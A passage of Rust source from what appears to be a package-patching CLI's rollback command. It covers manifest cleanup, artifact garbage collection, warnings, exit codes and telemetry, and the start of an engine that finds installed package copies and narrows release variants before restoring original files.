            // A vendor-owned manifest purl is removable only when its
            // ledger entry was cleanly reverted this run (drift-keeps and
            // failures keep the record; the matching mirrors the
            // ledger-key / base-purl / qualifier-stripped triple).
            let vendored_reverted_ok = |purl: &str| {
                vendored_leg.reverted.iter().any(|key| {
                    vendor_entries
                        .iter()
                        .find(|(k, _)| k == key)
                        .is_some_and(|(k, e)| e.covers_purl(k, purl))
                })
            };
            let succeeded_purls: HashSet<String> = results
                .iter()
                .filter(|r| r.success)
                .map(|r| r.package_key.clone())
                .collect();
            // Bases whose attempted variant(s) failed hold their whole
            // group in the manifest (narrowed-away siblings included).
            let failed_bases: HashSet<&str> = failed_purls
                .iter()
                .map(|p| strip_purl_qualifiers(p))
                .collect();
            let mut removable: Vec<String> = manifest_scope
                .iter()
                .filter(|purl| {
                    if failed_purls.contains(*purl) {
                        return false;
                    }
                    if !project_state && purl_keys_cover(&project_vendored_keys, purl) {
                        return false;
                    }
                    if vendored_excluded.contains(purl) {
                        return vendored_reverted_ok(purl);
                    }
                    // A vendored Cargo crate whose shared-cache copy the
                    // in-place leg restored too (#336) needs BOTH legs done.
                    if purl_keys_cover(&vendored_keys, purl) && !vendored_reverted_ok(purl) {
                        return false;
                    }
                    succeeded_purls.contains(*purl)
                        || not_installed.contains(purl)
                        || superseded.contains(purl)
                        || (narrowed_out.contains(purl)
                            && !failed_bases.contains(strip_purl_qualifiers(purl)))
                })
                .cloned()
                .collect();
            removable.sort();
            // Records restored (or found original, or not installed) here
            // whose copy in the other scope is still patched stay, with
            // their whole variant group (#450).
            let elsewhere = if cleanup_allowed {
                let probe: Vec<String> = removable
                    .iter()
                    .filter(|purl| {
                        (succeeded_purls.contains(*purl) || not_installed.contains(purl))
                            && !vendored_excluded.contains(purl)
                            && !purl_keys_cover(&vendored_keys, purl)
                    })
                    .cloned()
                    .collect();
                let this_scope: HashSet<&str> =
                    results.iter().map(|r| r.package_path.as_str()).collect();
                patched_in_other_scope(&probe, &manifest, &args.common, &socket_dir, &this_scope)
                    .await
            } else {
                Vec::new()
            };
            if !elsewhere.is_empty() {
                let kept_bases: HashSet<&str> = elsewhere
                    .iter()
                    .map(|(purl, _)| strip_purl_qualifiers(purl))
                    .collect();
                removable.retain(|purl| !kept_bases.contains(strip_purl_qualifiers(purl)));
                for (purl, path) in &elsewhere {
                    run_warnings.push((
                        "patched_in_other_scope".into(),
                        patched_in_other_scope_warning(purl, path, &args.common),
                    ));
                }
            }

            // The manifest is rewritten only when an entry actually leaves
            // it; an emptied manifest stays on disk as `{"patches": {}}`
            // (it carries any legacy setup block and `list`/`apply`/`repair`'s
            // empty-vs-missing exit codes) — never deleted.
            let mut removed: Vec<String> = Vec::new();
            let mut updated_manifest = manifest.clone();
            let mut manifest_write_failed: Option<String> = None;
            if cleanup_allowed && !removable.is_empty() {
                updated_manifest
                    .patches
                    .retain(|purl, _| !removable.contains(purl));
                removed = removable;
                if !args.common.dry_run {
                    if let Err(e) = write_manifest(&manifest_path, &updated_manifest).await {
                        manifest_write_failed = Some(e.to_string());
                        removed.clear();
                        updated_manifest = manifest.clone();
                    }
                }
            }

            // ── GC ───────────────────────────────────────────────────────
            // Removal retains originals for active patches. Those of a dropped
            // not-installed entry (possibly a crawler miss) are kept out of
            // this sweep too, but nothing reads them once the record is gone
            // (see `format_not_installed_note`): the next sweep takes them.
            let mut gc: Option<GcReport> = None;
            if cleanup_allowed {
                let references = ArtifactReferences::after_removal(
                    &manifest,
                    &updated_manifest,
                    removed
                        .iter()
                        .filter(|p| not_installed.contains(p))
                        .map(String::as_str),
                );
                let sweep = references.sweep(&socket_dir, args.common.dry_run).await;
                for (label, result) in [
                    ("blob", &sweep.blobs),
                    ("diffs", &sweep.diffs),
                    ("packages", &sweep.packages),
                ] {
                    if let Some(detail) = crate::ui::sweep_failure(label, result) {
                        run_warnings.push(("cleanup_failed".into(), detail));
                    }
                }
                gc = Some(GcReport::from_passes(
                    sweep.blobs.as_ref().ok(),
                    sweep.diffs.as_ref().ok(),
                    sweep.packages.as_ref().ok(),
                ));
            }
            let gc_bytes_freed = gc.map_or(0, |gc| gc.bytes_freed);

            // ── run-level warnings ───────────────────────────────────────
            // The jar that vendored mode kept for a Bazel hub alone is in
            // no installed tree: the next Bazel build takes the hub's own.
            let of_hub = |key: &String| {
                let flavor = socket_patch_core::vendor::maven_repo::HUB_FLAVOR;
                let hub = |(k, e): &(String, socket_patch_core::vendor::VendorEntry)| {
                    k == key && e.flavor.as_deref() == Some(flavor)
                };
                vendor_entries.iter().any(hub)
            };
            let advised = ReinstallAdvised::of(
                vendored_leg
                    .warnings
                    .iter()
                    .chain(hosted_leg.warnings.iter())
                    .map(|(code, _)| code.as_str()),
            );
            // Only packages that are NOT also handled in place keep
            // patched bytes. A successful in-place result that verified
            // files leaves the installed tree original: restored now,
            // restorable (dry run), or already original (never
            // patched). None of those has anything left to reinstall.
            let restored = handled_in_place(&results);
            let base_of = |key: &str| {
                vendor_entries
                    .iter()
                    .find(|(k, _)| k == key)
                    .map(|(_, e)| e.base_purl.clone())
            };
            let still_patched = vendored_leg
                .reverted
                .iter()
                .filter(|key| !of_hub(key))
                .chain(vendored_leg.preserved.iter())
                .chain(hosted_leg.reverted.iter())
                .filter(|key| {
                    !restored.contains(strip_purl_qualifiers(key))
                        && !base_of(key).is_some_and(|b| restored.contains(b.as_str()))
                        // A gem the unwind brought back to its upstream
                        // build, or found on it already (#2214).
                        && !hosted_leg.refreshed_installs.contains(key.as_str())
                        && !vendored_leg.upstream_installs.contains(key.as_str())
                })
                .count();
            if still_patched > 0 {
                run_warnings.push((
                    "reinstall_required".into(),
                    format!(
                        "unwired packages keep their patched bytes in installed trees until \
                         the next package-manager install{}",
                        reinstall_qualifiers(advised)
                    ),
                ));
            }
            if args.preserve_state && !hosted_leg.reverted.is_empty() {
                run_warnings.push(hosted_state_not_preservable_warning());
            }
            if !path_scope.is_empty() {
                let scope = path_scope.bind(&cwd);
                let out_of_scope: Vec<&str> = results
                    .iter()
                    .filter(|r| {
                        r.success
                            && !r.files_rolled_back.is_empty()
                            && !scope.matches(Path::new(&r.package_path))
                    })
                    .map(|r| r.package_key.as_str())
                    .collect();
                if !out_of_scope.is_empty() {
                    run_warnings.push((
                        "out_of_scope_copies_restored".into(),
                        format!(
                            "rollback restores every installed copy of a selected patch; \
                             {} restored cop{} outside the given paths",
                            out_of_scope.len(),
                            if out_of_scope.len() == 1 {
                                "y lives"
                            } else {
                                "ies live"
                            }
                        ),
                    ));
                }
            }
            // The human path's warning lines: every run warning except the
            // ones already said another way — the corrupt-ledger skips
            // (printed as errors below), `reinstall_required` (the Note
            // below), and the vendored leg's own warnings (printed inline
            // as they happened). Hosted replay warnings are printed here.
            let mut human_warnings: Vec<(String, String)> = run_warnings
                .iter()
                .filter(|(code, _)| {
                    !matches!(
                        code.as_str(),
                        "vendor_state_unreadable" | "reinstall_required"
                    )
                })
                .chain(hosted_leg.warnings.iter())
                .cloned()
                .collect();
            vendored_leg
                .warnings
                .iter()
                .chain(hosted_leg.warnings.iter())
                .for_each(|(code, detail)| run_warnings.push((code.clone(), detail.clone())));
            // Every leg and the orphan sweep are done with the Go copies.
            let ignored = crate::commands::sync_bazelignore(&args.common, true).await;
            run_warnings.extend(ignored.into_iter().map(|w| (w.code, w.detail)));
            // A restored package whose ownership could not be put back, or
            // whose stale bytecode could not be removed (the engine reports
            // it on `error` with `success: true`), is restored but worth a
            // note, here and in the envelope.
            for r in results.iter().filter(|r| r.success) {
                if let Some(note) = &r.error {
                    let codes = socket_patch_core::patch::apply::advisory_warning_codes(note);
                    let codes = if codes.is_empty() {
                        vec!["ownership_not_restored"]
                    } else {
                        codes
                    };
                    let detail = format!("{}: {note}", r.package_key);
                    // One human line per note, one envelope entry per code.
                    human_warnings.push((codes[0].to_string(), detail.clone()));
                    run_warnings.extend(codes.iter().map(|c| (c.to_string(), detail.clone())));
                }
            }
            // A restored package's PyPI `RECORD` warning is `sidecars[]`
            // under `--json`; a person reads it here. No other sidecar
            // advisory is printed by a rollback.
            human_warnings.extend(
                sidecar_warning_lines(&results)
                    .into_iter()
                    .map(|line| ("sidecar_advisory".to_string(), line)),
            );

            // ── status / exit ────────────────────────────────────────────
            // Not-installed entries never flip the exit code (see
            // `RollbackOutcome`). Everything that leaves the system still
            // patched DOES: agent failures, vendored drift-keeps and
            // failures, hosted refusals, corrupt
            // ledgers, and a failed manifest write.
            let success = agent_success
                && vendored_leg.kept.is_empty()
                && vendored_leg.failed.is_empty()
                && hosted_leg.failed.is_empty()
                && contested.is_none()
                && !vendor_corrupt
                && manifest_write_failed.is_none()
                && invalid_keys.is_empty();
            // Telemetry's count spans every leg (#1066), like the envelope's
            // `summary.rolledBack`.
            let rolled_back_total = results
                .iter()
                .filter(|r| r.success && !r.files_rolled_back.is_empty())
                .count()
                + vendored_leg.reverted.len()
                + vendored_leg.preserved.len()
                + hosted_leg.reverted.len();

            if let Some(e) = &manifest_write_failed {
                if !args.common.json {
                    eprintln!("Error: Failed to update the manifest: {e}");
                }
                run_warnings.push((
                    "manifest_write_failed".into(),
                    format!("failed to update the manifest: {e}"),
                ));
            }

            // Telemetry names the patches the `--json` envelope's events
            // name, so the two cannot disagree: the same report, built
            // without the run-level extras no event of it carries.
            let reported_patches =
                reported_rollback_patches(&build_rollback_envelope(&RollbackReport {
                    dry_run: args.common.dry_run,
                    success,
                    manifest: &manifest,
                    results: &results,
                    not_installed: &not_installed,
                    unsupported_skips: &unsupported_skips,
                    invalid_keys: &invalid_keys,
                    project_owned: if project_state {
                        &[]
                    } else {
                        &vendored_excluded
                    },
                    vendored: &vendored_leg,
                    vendor_entries: &vendor_entries,
                    hosted: &hosted_leg,
                    hosted_pins: &hosted_pins,
                    contested: contested.as_deref(),
                    removed: &removed,
                    gc: None,
                    warnings: &[],
                    paths: path_scope.raw(),
                }));

            if args.common.json {
                // The GC was requested (not `--preserve-state`) but could not
                // run: `gc` stays absent and this warning says why.
                if !args.preserve_state && gc.is_none() {
                    let why = if aborted {
                        "the rollback aborted before restoring anything, so the revert data a \
                         retry needs was kept"
                    } else {
                        "the vendor ledger is unreadable, so artifact ownership cannot be \
                         established"
                    };
                    run_warnings.push(("gc_skipped".into(), format!("artifact GC skipped: {why}")));
                }
                run_warnings.extend(commit_recovery.map(|w| (w.code, w.detail)));
                let env = build_rollback_envelope(&RollbackReport {
                    dry_run: args.common.dry_run,
                    success,
                    manifest: &manifest,
                    results: &results,
                    not_installed: &not_installed,
                    unsupported_skips: &unsupported_skips,
                    invalid_keys: &invalid_keys,
                    project_owned: if project_state {
                        &[]
                    } else {
                        &vendored_excluded
                    },
                    vendored: &vendored_leg,
                    vendor_entries: &vendor_entries,
                    hosted: &hosted_leg,
                    hosted_pins: &hosted_pins,
                    contested: contested.as_deref(),
                    removed: &removed,
                    gc,
                    warnings: &run_warnings,
                    paths: path_scope.raw(),
                });
                println!("{}", env.to_pretty_json());
            } else if !args.common.silent && results.is_empty() {
                print_project_owned(&args.common, &vendored_excluded);
            } else if !args.common.silent {
                print_project_owned(&args.common, &vendored_excluded);
                let cwd_abs = std::fs::canonicalize(&cwd).unwrap_or_else(|_| cwd.clone());
                let lines = if args.common.dry_run {
                    format_rollback_dry_run_counts(&results, &cwd_abs)
                } else {
                    format_rollback_results(&results, &cwd_abs, crate::ui::Style::stdout())
                };
                for line in lines {
                    println!("{line}");
                }
                // The report above is on stdout; the run exits 1, so the
                // error stream says so too.
                if results.iter().any(|r| !r.success) {
                    eprintln!("{}", format_rollback_failed(args.common.dry_run));
                }

                if args.common.verbose {
                    println!("\nDetailed verification:");
                    for result in &results {
                        println!("  {}:", result.package_key);
                        for f in &result.files_verified {
                            // Same labels as the JSON status strings, with the
                            // underscores humanized (`already_original` →
                            // `already original`).
                            let status_str =
                                verify_rollback_status_str(&f.status).replace('_', " ");
                            println!("    {} [{}]", f.file, status_str);
                            if let Some(ref msg) = f.message {
                                println!("      message: {msg}");
                            }
                            if let Some(ref h) = f.current_hash {
                                println!("      current:  {h}");
                            }
                            if let Some(ref h) = f.expected_hash {
                                println!("      expected: {h}");
                            }
                            if let Some(ref h) = f.target_hash {
                                println!("      target:   {h}");
                            }
                        }
                    }
                }
            }

            // Apply's unmatched warning, rollback-side — informational only
            // (the run still exits 0; see `RollbackOutcome`), so --silent
            // mutes it like every other non-error notice. Printed before
            // the manifest-removal list that names the same purls.
            if !args.common.json && !args.common.silent && !not_installed.is_empty() {
                // Separate it from the per-package report only when one
                // was printed above.
                if !results.is_empty() {
                    eprintln!();
                }
                eprintln!(
                    "Warning: {} had no matching installed package:",
                    plural(not_installed.len(), "manifest patch", "manifest patches")
                );
                for purl in &not_installed {
                    eprintln!("  - {purl}");
                }
                // The ones whose record this run drops are tracked by
                // nothing afterwards: say what that leaves, and the remedy.
                let dropped = not_installed
                    .iter()
                    .filter(|purl| removed.contains(purl))
                    .count();
                if let Some(note) = format_not_installed_note(dropped, args.common.dry_run) {
                    eprintln!("{note}");
                }
            }

            if !args.common.json && !args.common.silent {
                if args.common.dry_run {
                    if cleanup_allowed && !removed.is_empty() {
                        println!(
                            "\nWould remove {} from manifest:",
                            plural(removed.len(), "patch", "patches")
                        );
                        for purl in &removed {
                            println!("  - {purl}");
                        }
                    }
                } else if !removed.is_empty() && removal_already_listed(&results, &removed) {
                    // The block above just named each of them.
                    println!(
                        "\nRemoved {} from manifest.",
                        plural(removed.len(), "patch", "patches")
                    );
                } else if !removed.is_empty() {
                    println!(
                        "\nRemoved {} from manifest:",
                        plural(removed.len(), "patch", "patches")
                    );
                    for purl in &removed {
                        println!("  - {purl}");
                    }
                } else if args.preserve_state && has_work {
                    println!(
                        "\n{}",
                        format_preserved_note(manifest_scope.len(), vendored_leg.preserved.len())
                    );
                }
                if gc_bytes_freed > 0 {
                    // Under the removal it follows from; on its own
                    // otherwise.
                    if removed.is_empty() {
                        println!();
                    }
                    println!("{}", format_gc_freed(gc_bytes_freed, args.common.dry_run));
                }
                if still_patched > 0 {
                    println!(
                        "\n{}",
                        format_reinstall_note(still_patched, args.common.dry_run, advised)
                    );
                }
            }

            // Non-error run warnings (out-of-scope copies restored, cleanup
            // failures, hosted replay notes, ...): the JSON envelope's
            // `warnings[]`, one stderr line each here.
            if !args.common.json && !args.common.silent {
                for (_, detail) in &human_warnings {
                    eprintln!("Warning: {detail}");
                }
            }

            // Error-class notices print even under --silent ("errors only,
            // never nothing"): drift-keeps and corrupt-ledger skips drive
            // exit 1, so a silent run must still say why. Printed after
            // the summary blocks so they are the last thing on screen.
            if !args.common.json {
                for (key, why) in &invalid_keys {
                    eprintln!("{}", format_rollback_failure(key, why));
                }
                for (key, reason) in &vendored_leg.kept {
                    eprintln!("Error: Kept vendored state for {key}: {reason}");
                }
                for (code, detail) in &run_warnings {
                    if code == "vendor_state_unreadable" {
                        eprintln!("Error ({code}): {}", crate::ui::sentence_case(detail));
                    }
                }
            }

            // Someone at a terminal who named the patches to take off is
            // told how to report them. Never a dry run, `--json`,
            // `--silent`, a pipe or an agent's terminal.
            if success
                && !args.targets.is_empty()
                && !args.common.dry_run
                && !args.common.json
                && !args.common.silent
                && crate::ui::attended(crate::ui::Stream::Stdout)
            {
                if let Some(hint) = report_hint(&reported_patches) {
                    println!("\n{}", crate::ui::dim(&hint, crate::ui::stdout_color()));
                }
            }

            let run = rollback_run(&args, rolled_back_total);
            if success {
                track_patch_rolled_back(run, &reported_patches, &telemetry).await;
            } else {
                track_patch_rollback_failed(
                    "rollback_failed",
                    "One or more rollbacks failed",
                    run,
                    &reported_patches,
                    &telemetry,
                )
                .await;
            }

            if success {
                0
            } else {
                1
            }
        }
        Err(e) => {
            track_unstarted(&args, "rollback_failed", &e, &telemetry).await;
            if args.common.json {
                println!(
                    "{}",
                    error_envelope(
                        args.common.dry_run,
                        EnvelopeError::new("rollback_failed", e)
                    )
                    .to_pretty_json()
                );
            } else {
                // Errors print even under --silent ("errors only", never
                // "nothing"): exit 1 with no message would be undiagnosable.
                eprintln!("Error: {}", crate::ui::sentence_case(&e));
            }
            1
        }
    }
}

/// The in-place (agent) rollback engine over an already-loaded `manifest`.
/// `vendored_keys` is the ledger's ownership set (see
/// [`VendorState::purl_keys`]): vendor-owned purls are excluded from the
/// in-place restore, except a vendored Cargo crate whose shared-cache copy
/// still carries an agent-mode patch (#336). Both `run()` and `remove`'s delegation load each
/// store once under the lock and thread it in here.
pub(crate) async fn rollback_patches_inner(
    common: &GlobalArgs,
    socket_dir: &Path,
    manifest: &PatchManifest,
    vendored_keys: &HashSet<PurlKey>,
    selection: InnerSelection<'_>,
    // Manifest purl -> the hosted uuid a live lockfile pin superseded its
    // record with ([`superseded_by_hosted`]); empty when no hosted pin
    // replaces a recorded patch.
    superseded: &HashMap<String, String>,
    // The run's client, built here only when the blob download below
    // actually fires (and then once: constructing one per phase printed
    // the core client's "No SOCKET_API_TOKEN set" notice once per
    // construction).
    api_client: &RunApiClient,
) -> Result<RollbackOutcome, String> {
    let mut blobs_path = socket_dir.join("blobs");

    let selected = match &selection {
        InnerSelection::Identifier(identifier) => find_patches_to_rollback(manifest, *identifier),
        InnerSelection::Scope { purls, .. } => manifest
            .patches
            .keys()
            .filter(|purl| purls.contains(*purl))
            .cloned()
            .collect(),
    };

    if selected.is_empty() {
        match &selection {
            InnerSelection::Identifier(Some(identifier)) => {
                return Err(format!("No patch found matching identifier: {identifier}"));
            }
            InnerSelection::Identifier(None) => {
                if !common.silent && !common.json {
                    println!("{}", no_patches_left(common));
                }
            }
            InnerSelection::Scope { announce_empty, .. } => {
                // No-match errors were the resolver's job; an empty scoped
                // selection here just means the work lives in other legs.
                if *announce_empty && !common.silent && !common.json {
                    println!("{}", no_patches_left(common));
                }
            }
        }
        return Ok(RollbackOutcome {
            success: true,
            results: Vec::new(),
            vendored_skipped: Vec::new(),
            not_installed: Vec::new(),
            narrowed_out: Vec::new(),
            aborted: false,
            warnings: Vec::new(),
            superseded: Vec::new(),
        });
    }

    // Vendor-owned purls are excluded from in-place rollback: their patch
    // lives in the committed `.socket/vendor/` artifact + lock wiring, not
    // in the installed tree, so before-blob restoration is meaningless
    // there (and would only hash-mismatch). `remove` reverts vendoring;
    // `vendor --revert` undoes it wholesale. Matching mirrors apply's
    // ledger-key / base-purl / qualifier-stripped triple; the caller
    // degrades unreadable state to "nothing vendored".
    let (vendored_purls, mut rollback_purls): (Vec<_>, Vec<_>) = selected
        .into_iter()
        .partition(|purl| purl_keys_cover(vendored_keys, purl));
    // Except a vendored Cargo crate whose shared registry-cache copy still
    // carries an earlier agent-mode patch (#336): vendoring never touched
    // that copy, and the manifest record about to be dropped holds the only
    // before-blobs that can restore it. Only a copy that is actually
    // patched is restored — the vendored copy under `.socket/vendor/` is
    // never a rollback location — so a plain vendored crate (cache copy
    // absent or pristine) is skipped exactly as before. A project `vendor/`
    // dir (`cargo vendor`) hides the registry cache from the crawl, so its
    // copies are looked up there too: the record is dropped after this run,
    // and an unrestored copy would be orphaned with no before-blobs.
    let cache_patched = crate::ecosystem_dispatch::cargo_copies_still_patched(
        manifest,
        &vendored_purls,
        &common.crawler_options(),
        &blobs_path,
        true,
    )
    .await;
    let (cache_targets, mut vendored_skipped): (Vec<_>, Vec<_>) = vendored_purls
        .into_iter()
        .partition(|purl| cache_patched.contains(purl));
    rollback_purls.extend(cache_targets);
    vendored_skipped.sort();
    if rollback_purls.is_empty() {
        // Everything targeted is vendor-owned: a benign skip, not an error
        // (and not `not_found` — the identifier did match).
        return Ok(RollbackOutcome {
            success: true,
            results: Vec::new(),
            vendored_skipped,
            not_installed: Vec::new(),
            narrowed_out: Vec::new(),
            aborted: false,
            warnings: Vec::new(),
            superseded: Vec::new(),
        });
    }

    // Nothing here creates `.socket/blobs`: the engine only READS blobs,
    // and the missing-blob download creates the directory itself when (and
    // only when) it has something to write — so a rollback whose blobs are
    // cached or whose files are already original leaves no empty blobs
    // dir behind. A regular FILE squatting on the path is corrupt state,
    // though: refuse up front rather than misreport it as N "Before blob
    // not found" failures.
    if !common.dry_run {
        if let Ok(meta) = tokio::fs::metadata(&blobs_path).await {
            if !meta.is_dir() {
                return Err(format!("{} is not a directory", blobs_path.display()));
            }
        }
    }

    // Discovery, variant selection and restore all use these same keys.
    // An out-of-scope record must never trigger a download or abort.
    let partitioned = partition_purls(&rollback_purls, common.ecosystems.as_deref());
    let in_scope: HashSet<_> = partitioned.values().flatten().map(String::as_str).collect();
    let filtered_manifest = manifest_subset(manifest, |purl, _| in_scope.contains(purl));

    let crawler_options = common.crawler_options();

    // Multi-copy aware: npm nests genuine duplicates of one `name@version`,
    // so the resolver returns EVERY physical copy per PURL. Restoring only
    // one would leave the other copy still patched (silently divergent from
    // the manifest's rolled-back state). The rollback loop below restores
    // every copy.
    let mut all_packages_multi = find_all_packages_for_rollback(
        &partitioned,
        &crawler_options,
        common.silent || common.json,
    )
    .await;
    // Boxed, so this frame, which stays on the stack for the whole
    // rollback, holds a pointer and not the future (see `boxed`).
    let blobs_dir = socket_dir.join("blobs");
    crate::ecosystem_dispatch::boxed(|| {
        drop_untouched_unloaded_gem_copies(
            &mut all_packages_multi,
            &filtered_manifest,
            &crawler_options,
            &blobs_dir,
        )
    })
    .await;
    // The shared-cache copies of the vendored Cargo crates restored above
    // (#336), including those a `cargo vendor` dir hides from the crawl.
    let cache_purls: Vec<String> = cache_patched
        .into_iter()
        .filter(|p| in_scope.contains(p.as_str()))
        .collect();
    if !cache_purls.is_empty() {
        let shadowed =
            crate::ecosystem_dispatch::find_cargo_copies(cache_purls, &crawler_options, true).await;
        for (purl, paths) in shadowed {
            let copies = all_packages_multi.entry(purl).or_default();
            for path in paths {
                if !copies.contains(&path) {
                    copies.push(path);
                }
            }
        }
    }
    // One restore per physical copy, as apply patches them (#633).
    distinct_npm_copies(&mut all_packages_multi).await;

    // One representative path per PURL for the "is it installed" checks and
    // the abort envelope's path display. The before-blob gate and the
    // per-copy restore use `all_packages_multi`: copies drift independently,
    // so which blobs a rollback needs is NOT identical across copies (an
    // already-original root copy says nothing about a still-patched nested
    // duplicate).
    let all_packages: HashMap<String, PathBuf> = all_packages_multi
        .iter()
        .filter_map(|(purl, paths)| paths.first().map(|p| (purl.clone(), p.clone())))
        .collect();

    // Local-redirect rollback (local-mode go) drops a project-local redirect
    // and reads nothing out of the ecosystem's package store, so — unlike an
    // in-place restore — it must NOT depend on the crawler finding the package
    // there. A directory `replace` makes go skip downloading the replaced
    // module entirely, so a clone of a repo that committed `go.mod` +
    // `.socket/go-patches/` + `.socket/manifest.json` (the documented golang
    // workflow) has no module-cache copy for discovery to find. Without this
    // fallback the redirect silently survived the rollback: `rollback`
    // reported success while the build kept linking the patched copy, and
    // `remove` (which delegates here) then deleted the manifest record,
    // leaving an active patch nothing tracks. Scoped to `filtered_manifest` so
    // `--ecosystems` still applies.
    let undiscovered_redirects: Vec<String> = filtered_manifest
        .patches
        .keys()
        .filter(|purl| is_local_go(purl, common) && !all_packages.contains_key(*purl))
        .cloned()
        .collect();

    // Group discovered packages by base PURL. A release-variant
    // `package@version` (PyPI/RubyGems/Maven) may have several variants
    // in the manifest that `merge_qualified` resolves to the same
    // installed package dir. Rolling back a variant that is *not* present
    // on disk would HashMismatch and report a spurious failure, so —
    // mirroring apply — we collapse each group to the variant(s) whose
    // hashes actually match the installed bytes. PyPI/RubyGems yield one
    // such variant; Maven's coexisting classifier jars may yield several.
    //
    // Non-variant ecosystems (npm/cargo/go/…) have no qualifiers, but npm
    // does have genuine MULTIPLE physical copies of one `name@version`
    // (nested dupes, diamonds, `file:` dups). Those must NOT be collapsed
    // into a release-variant group — each copy is restored independently —
    // so they are pushed straight to `rollback_targets`. Only the
    // release-variant ecosystems (whose multiple qualified PURLs share ONE
    // install dir) go through the group + narrow path.
    let mut rollback_targets: Vec<CopyTarget> = Vec::new();
    let mut groups: HashMap<String, Vec<(&String, &PathBuf)>> = HashMap::new();
    // Maven: grouped by (base purl, copy) — `~/.m2` and each Gradle cache
    // are distinct installs whose variants and state differ per copy.
    let jvm_scope = if partitioned.contains_key(&Ecosystem::Maven) {
        Some(JvmScope::of(common).await)
    } else {
        None
    };
    let mut maven_groups: Vec<((String, PathBuf), Vec<&String>, bool)> = Vec::new();
    for (purl, pkg_paths) in &all_packages_multi {
        if let Some(scope) = jvm_scope
            .as_ref()
            .filter(|_| Ecosystem::from_purl(purl) == Some(Ecosystem::Maven))
        {
            // Every writable copy: the read-only cache is never written,
            // but a `~/.m2` copy this Gradle-only build no longer reads
            // (`m2_ignored`) is still restored. An earlier apply wrote it
            // (before the gate existed, or while `mavenLocal()` was
            // declared); skipping it would leave the shared jar patched
            // with no record to restore it from once `remove` drops the
            // entry. Only bytes that verify as this record's afterHash
            // are ever put back, and a Maven build that wants the patch
            // re-applies it from its own manifest. Such a copy never
            // decides the run's outcome, though (`CopyTarget::unconsumed_m2`):
            // the build does not read it, so one another build re-patched
            // or rebuilt, or whose backup lives in that other project, is
            // left with a warning instead of failing this rollback/remove.
            let copies = scope.split(pkg_paths);
            let tagged = copies
                .consumed
                .iter()
                .map(|p| (p, false))
                .chain(copies.m2_ignored.iter().map(|p| (p, true)));
            for (pkg_path, unconsumed) in tagged {
                let key = (strip_purl_qualifiers(purl).to_string(), pkg_path.clone());
                match maven_groups.iter_mut().find(|(k, _, _)| *k == key) {
                    Some((_, purls, _)) => purls.push(purl),
                    None => maven_groups.push((key, vec![purl], unconsumed)),
                }
            }
        } else if Ecosystem::from_purl(purl).is_some_and(|e| e.supports_release_variants()) {
            for pkg_path in pkg_paths {
                groups
                    .entry(strip_purl_qualifiers(purl).to_string())
                    .or_default()
                    .push((purl, pkg_path));
            }
        } else {
            for pkg_path in pkg_paths {
                rollback_targets.push(CopyTarget::plain(purl, pkg_path));
            }
        }
    }

    // Resolve which variant(s) each base PURL will actually roll back,
    // BEFORE the before-blob gate below, so the gate covers only them.
    // Narrowed-away sibling variants (same base, distribution NOT on disk)
    // are collected so the CLI boundary's manifest-cleanup default can
    // drop them alongside their attempted siblings — a rolled-back
    // package must not leave half its variant group in the manifest
    // (remove's identifier flow drops the whole group the same way).
    let mut narrowed_out: Vec<String> = Vec::new();
    let mut selector = VariantSelector::default();
    for (_base, entries) in groups {
        if entries.len() == 1 {
            rollback_targets.extend(
                entries
                    .into_iter()
                    .map(|(purl, path)| CopyTarget::plain(purl, path)),
            );
            continue;
        }
        // Narrow PER COPY: one gem home can hold several builds of the
        // version (`x-1.0/` beside `x-1.0-x86_64-linux/`, #1092), each
        // patched with its own variant, so the first copy's variant says
        // nothing about the others.
        let mut purls: Vec<&String> = Vec::new();
        let mut paths: Vec<&PathBuf> = Vec::new();
        for (purl, path) in &entries {
            if !purls.contains(purl) {
                purls.push(purl);
            }
            if !paths.contains(path) {
                paths.push(path);
            }
        }
        let candidates: Vec<(&str, &HashMap<String, PatchFileInfo>)> = purls
            .iter()
            .filter_map(|purl| {
                filtered_manifest
                    .patches
                    .get(*purl)
                    .map(|p| (purl.as_str(), &p.files))
            })
            .collect();
        let mut chosen: Vec<(&PathBuf, Vec<&str>)> = Vec::new();
        let mut unmatched: Vec<&PathBuf> = Vec::new();
        for path in &paths {
            let matched = selector.select(path, &candidates).await;
            if matched.is_empty() {
                unmatched.push(path);
            } else {
                chosen.push((path, matched.iter().map(|&i| candidates[i].0).collect()));
            }
        }
        for path in unmatched {
            // A gem build matching no variant beside a sibling build that
            // does holds another distribution: nothing of this patch was
            // ever written there.
            let sibling_matched = chosen
                .iter()
                .any(|(other, _)| *other != path && other.parent() == path.parent());
            if sibling_matched && purls.iter().all(|p| p.starts_with("pkg:gem/")) {
                continue;
            }
            // No variant matches the installed distribution (e.g. a
            // locally-modified file). Fall back to attempting every
            // variant so the per-file verification surfaces the mismatch
            // rather than silently skipping the package.
            chosen.push((path, candidates.iter().map(|(purl, _)| *purl).collect()));
        }
        let attempted: HashSet<&str> = chosen
            .iter()
            .flat_map(|(_, purls)| purls.iter().copied())
            .collect();
        // Narrowed-away variants: their distribution is on no copy.
        narrowed_out.extend(
            purls
                .iter()
                .filter(|p| !attempted.contains(p.as_str()))
                .map(|p| (*p).clone()),
        );
        rollback_targets.extend(
            entries
                .into_iter()
                .filter(|(purl, path)| {
                    chosen
                        .iter()
                        .any(|(p, purls)| p == path && purls.contains(&purl.as_str()))
                })
                .map(|(purl, path)| CopyTarget::plain(purl, path)),
        );
    }
    drop(selector);
    let (maven_targets, maven_narrowed) =
        maven_rollback_targets(&maven_groups, &filtered_manifest).await;
    rollback_targets.extend(maven_targets);
    narrowed_out.extend(maven_narrowed);
    narrowed_out.sort();
    narrowed_out.dedup();

    // Check for missing beforeHash blobs — AFTER discovery and variant
    // narrowing, so the gate covers ONLY the packages this run will
    // actually attempt to restore in place:
    //
    //   * Narrowed-away sibling variants (they describe a distribution
    //     that is not on disk) don't gate: that variant is never attempted.
    //   * In-scope purls the crawler could NOT resolve (package not
    //     installed) don't gate either: there is nothing on disk to
    //     restore, so no before-blob is ever read for them (apply reports
    //     the same entry as a benign `package_not_installed` skip). They
    //     surface via `not_installed` below instead.
    //   * Local-redirect PURLs (local-mode go) are excluded:
    //     their rollback just drops the project-local redirect + copy and
    //     reads no blobs, so a missing before-blob must not block an
    //     offline redirect rollback.
    let attempted_purls: HashSet<&str> = rollback_targets.iter().map(|t| t.purl.as_str()).collect();
    let gate_manifest = before_blob_gate_manifest(&filtered_manifest, &attempted_purls, common);

    // Apply's `unmatched` twin: in-scope manifest entries the crawler found
    // no installed package for. Undiscovered local redirects are NOT
    // not-installed — their rollback runs from the manifest alone (the
    // fallback loop below). Sorted so every consumer sees a deterministic
    // order across the manifest HashMap's iteration order.
